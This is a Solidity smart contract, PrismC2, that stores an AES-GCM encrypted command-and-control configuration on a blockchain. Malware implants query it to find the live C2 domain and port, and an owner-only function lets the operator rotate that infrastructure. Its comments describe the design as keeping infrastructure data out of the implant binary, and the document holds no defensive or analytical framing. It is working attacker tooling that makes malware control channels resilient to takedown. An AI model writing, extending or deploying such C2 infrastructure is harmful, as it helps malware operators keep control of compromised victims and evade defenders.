// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

/// @title PrismC2 — Blockchain-based C2 infrastructure resolution
/// @notice Stores an AES-256-GCM encrypted C2 config blob on-chain.
///         The implant queries getConfig(), decrypts with its embedded PSK,
///         and resolves the live C2 domain/port. No plaintext infrastructure
///         data touches the implant binary.
contract PrismC2 {

    /// @notice Encrypted config: nonce (12 bytes) || ciphertext || tag (16 bytes)
    bytes public encryptedConfig;

    /// @notice Monotonic version — bumps on every update so implants can detect rotations
    uint256 public version;

    /// @notice EVM chain id the contract was deployed on. Set in the
    ///         constructor and immutable; the implant pins against this
    ///         value (review #19) so a contract on a different chain
    ///         cannot be substituted for the operator's intended one.
    uint256 public immutable chainId;

    address public owner;
    address public pendingOwner;

    /// @notice Reasonable upper bound on the encrypted blob (nonce + config + tag).
    uint256 internal constant MAX_CONFIG_SIZE = 1024;

    event ConfigUpdated(uint256 indexed version, uint256 timestamp);
    event OwnershipTransferStarted(address indexed previousOwner, address indexed newOwner);
    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);

    modifier onlyOwner() {
        require(msg.sender == owner, "PRISM: unauthorized");
        _;
    }

    constructor(bytes memory _encryptedConfig) {
        require(_encryptedConfig.length <= MAX_CONFIG_SIZE, "PRISM: config too large");
        require(_encryptedConfig.length >= 28, "PRISM: config too small"); // nonce + tag minimum
        encryptedConfig = _encryptedConfig;
        owner = msg.sender;
        version = 1;
        chainId = block.chainid;
        emit ConfigUpdated(1, block.timestamp);
        emit OwnershipTransferred(address(0), msg.sender);
    }

    /// @notice Rotate C2 infrastructure. Operator encrypts new config with the
    ///         same PSK and calls this function. The chainId field is
    ///         unchanged — it tracks the chain this contract was deployed on.
    function updateConfig(bytes memory _newConfig) external onlyOwner {
        require(_newConfig.length <= MAX_CONFIG_SIZE, "PRISM: config too large");
        require(_newConfig.length >= 28, "PRISM: config too small");
        encryptedConfig = _newConfig;
        version++;
        emit ConfigUpdated(version, block.timestamp);
    }

    /// @notice Explicit getter (selector 0xc3f909d4). Anyone can read the
    ///         encrypted blob — without the PSK and GCM tag it's useless.
    function getConfig() external view returns (bytes memory) {
        return encryptedConfig;
    }

    /// @notice Two-step ownership: current owner proposes, nominee accepts. A
    ///         typo'd address in a single-step transfer would brick operator
    ///         control of the contract permanently.
    function transferOwnership(address _newOwner) external onlyOwner {
        require(_newOwner != address(0), "PRISM: zero address");
        require(_newOwner != owner, "PRISM: current owner");
        pendingOwner = _newOwner;
        emit OwnershipTransferStarted(owner, _newOwner);
    }

    /// @notice The nominated address claims ownership.
    function acceptOwnership() external {
        require(msg.sender == pendingOwner, "PRISM: not nominated");
        address old = owner;
        owner = msg.sender;
        delete pendingOwner;
        emit OwnershipTransferred(old, msg.sender);
    }
}

